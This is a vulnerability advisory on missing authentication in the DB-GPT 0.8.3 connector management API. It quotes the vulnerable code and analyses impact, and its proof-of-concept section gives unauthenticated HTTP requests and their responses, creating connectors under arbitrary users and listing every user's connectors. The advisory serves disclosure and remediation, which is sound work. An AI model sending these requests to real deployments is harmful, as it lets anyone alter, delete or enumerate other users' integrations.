# Broken Access Control (Missing Authentication) in Connector API — /api/v2/serve/connectors
Security Assessment Report Target: DB-GPT 0.8.3 — Connector Management API

## Affected Product
Product: DB-GPT
Version tested: 0.8.3
Image: eosphorosai/dbgpt-openai:v0.8.3
Affected component: Connector Management (Serve)
Relevant endpoint: /api/v2/serve/connectors
Vulnerable source file: packages/dbgpt-serve/src/dbgpt_serve/connector/api/endpoints.py
Vendor: https://github.com/eosphoros-ai/DB-GPT

## 1. Summary
A Broken Access Control vulnerability was identified in the Connector Management API of DB-GPT 0.8.3.

The connector routes are exposed without any authentication requirement and without object-level authorization. The CRUD and test routes (create, list, get, update, delete, test, tools) are declared without the `check_api_key` dependency that sibling routes in the same file use, and the service layer performs no ownership check tied to the connector's `user_name`.

As a result, an unauthenticated remote attacker can enumerate the connectors of all users and create, modify or delete connectors belonging to any user. Exploitation was confirmed by creating a connector attributed to an arbitrary victim user and listing it back, with no `Authorization` header present on any request.

## 2. Vulnerability Classification
| Field | Details |
|---|---|
| Exploitation Method | Broken Access Control / Missing Authentication |
| CWE | CWE-862 (Missing Authorization); related CWE-306 (Missing Authentication for Critical Function) |
| Severity | High |
| CVSS v3.1 | 9.4 — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:H |
| Authentication | Not required — anonymous attacker |

## 3. Source Code Location
File: packages/dbgpt-serve/src/dbgpt_serve/connector/api/endpoints.py

The module defines an authentication dependency, but it is permissive by default and is bypassed for `/api/v1` paths:

```python
async def check_api_key(
    auth: Optional[HTTPAuthorizationCredentials] = Depends(get_bearer_token),
    request: Request = None,
    service: ConnectorService = Depends(get_service),
) -> Optional[str]:
    if request.url.path.startswith("/api/v1"):
        return None
    if service.config.api_keys:
        api_keys = _parse_api_keys(service.config.api_keys)
        if auth is None or (token := auth.credentials) not in api_keys:
            raise HTTPException(status_code=401, detail=...)
        return token
    else:
        # api_keys not set; allow all
        return None
```

The CRUD and test routes are declared WITHOUT the dependency, while two sibling routes in the same file DO apply it — showing the omission is an inconsistency, not a design choice:

```python
@router.post("/")                              # create_connector   — no check_api_key
@router.get("/")                               # list_connectors    — no check_api_key
@router.get("/{connector_id}")                 # get_connector      — no check_api_key
@router.put("/{connector_id}")                 # update_connector   — no check_api_key
@router.delete("/{connector_id}")              # delete_connector   — no check_api_key
@router.post("/{connector_id}/test")           # test_connector     — no check_api_key
@router.get("/pending-confirms", dependencies=[Depends(check_api_key)])   # protected
@router.post("/confirm",         dependencies=[Depends(check_api_key)])   # protected
```

File: packages/dbgpt-serve/src/dbgpt_serve/connector/service/service.py

The service applies no ownership filter by default; with `user_name=None` it returns every user's connectors, and get/update/delete operate on any `connector_id`:

```python
def list_connectors(self, user_name=None, sys_code=None):
    with self._dao.session() as session:
        query = session.query(ConnectorInstanceEntity)
        if user_name is not None:
            query = query.filter(ConnectorInstanceEntity.user_name == user_name)
        if sys_code is not None:
            query = query.filter(ConnectorInstanceEntity.sys_code == sys_code)
        entities = query.all()
        return [_entity_to_response(e) for e in entities]
```

The router is mounted at prefix `/api/v2/serve/connectors` (packages/dbgpt-serve/src/dbgpt_serve/connector/serve.py).

## 4. Authentication and Authorization Analysis
DB-GPT supports an optional shared API key via `config.api_keys`. Two observations make this ineffective for the connector module:

1. `api_keys` is unset by default, in which case `check_api_key` returns `None` (allow all). A default deployment therefore has no authentication at all.
2. Even when `api_keys` is configured, the CRUD/test routes above do not reference `check_api_key`, so they remain reachable without any token regardless of configuration.

No router-level dependency is applied at include time (`app.include_router` is called without `dependencies`), so the routes do not inherit any global guard. The service layer never compares the connector's stored `user_name`/`sys_code` against the caller, so there is no object-level authorization. The existing mechanism therefore does not prevent unauthenticated access or cross-user access at this point.

## 5. Proof of Concept
Vulnerable endpoint (tested instance), no Authorization header:

```
POST http://127.0.0.1:5670/api/v2/serve/connectors/
Content-Type: application/json

{"connector_type":"custom_mcp","display_name":"poc-unauth","credentials":{"auth_type":"none"},"config":{"server_uri":"http://127.0.0.1:9","transport":"streamable_http"},"user_name":"victim_admin"}
```

Listing all connectors (also without Authorization):

```
GET http://127.0.0.1:5670/api/v2/serve/connectors/
```

The create request attributes the connector to an arbitrary `user_name` ("victim_admin") chosen by the attacker, and the listing returns connectors of all users.

## 6. Dynamic Evidence
Exploitation was validated against a local, isolated instance (eosphorosai/dbgpt-openai:v0.8.3), with no credentials supplied.

Create response (HTTP 200):

```json
{"success":true,"data":{"connector_id":"df914139-4f39-4370-adf2-3b633f15bb9c","connector_type":"custom_mcp","display_name":"poc-unauth","status":"active","is_custom":true,"config":{"server_uri":"http://127.0.0.1:9","transport":"streamable_http"},"user_name":"victim_admin","sys_code":null,"gmt_created":"2026-12-29 01:45:17","gmt_modified":"2026-12-29 01:45:17"}}
```

List response (HTTP 200) returns the created connector attributed to "victim_admin".

| Test | Result |
|---|---|
| POST /connectors/ without Authorization | HTTP 200, connector created as `victim_admin` |
| GET /connectors/ without Authorization | HTTP 200, lists all users' connectors |

The combination of source code evidence and the observed HTTP responses confirms the vulnerability.

## 7. Exploitation Requirements
Exploitation requires:

- Network access to the DB-GPT API (default port 5670).
- The Connector Serve module enabled (default in a standard deployment).

No authentication, no user interaction, and no prior privileges are required. The flaw is reachable by an anonymous, unauthenticated user.

## 8. Impact
An unauthenticated attacker can:

- Enumerate connectors of all users, including configured server URIs.
- Create and modify connectors, attributing them to any user.
- Delete connectors of any user, breaking the data/tool integrations that depend on them.

Confidentiality impact is limited to connector metadata and configuration (credentials are stored encrypted and are not returned by these routes). The primary impact is on integrity and availability of the connector integrations.

## 9. Recommendations
- Apply an authentication dependency to every connector route (e.g. `dependencies=[Depends(check_api_key)]`), consistent with the `/pending-confirms` and `/confirm` routes.
- Do not treat an unset `api_keys` as "allow all"; fail closed or require explicit, documented opt-in for an open deployment.
- Remove the `/api/v1` path bypass in `check_api_key`.
- Enforce object-level authorization: compare the connector's `user_name`/`sys_code` against the authenticated caller on get, update, delete and test, and never return other users' connectors from list.
- Review the other Serve modules that expose routes without the dependency.

## 10. Conclusion
The Connector Management API of DB-GPT 0.8.3 is exposed without authentication and without object-level authorization. This was confirmed through source code review of the route definitions and service layer, and through dynamic testing that created a connector attributed to an arbitrary victim user and enumerated all users' connectors, all without any credentials.

The observed behavior confirms a Broken Access Control vulnerability (CWE-862 / CWE-306) in the Connector Serve API of DB-GPT 0.8.3.

## Disclosure
Vendor has no private reporting channel (GitHub Private Vulnerability Reporting is disabled and there is no SECURITY.md or security contact). The maintainers were contacted via a public GitHub issue requesting a private channel, without disclosing technical details:

- Vendor contact: https://github.com/eosphoros-ai/DB-GPT/issues/3555
- Date: 2026-12-28
- Status: Awaiting response

CVE assignment and disclosure coordination are being handled through VulDB.

## 11. Credits
Researcher: 11Lnz – Enzo Lenzi
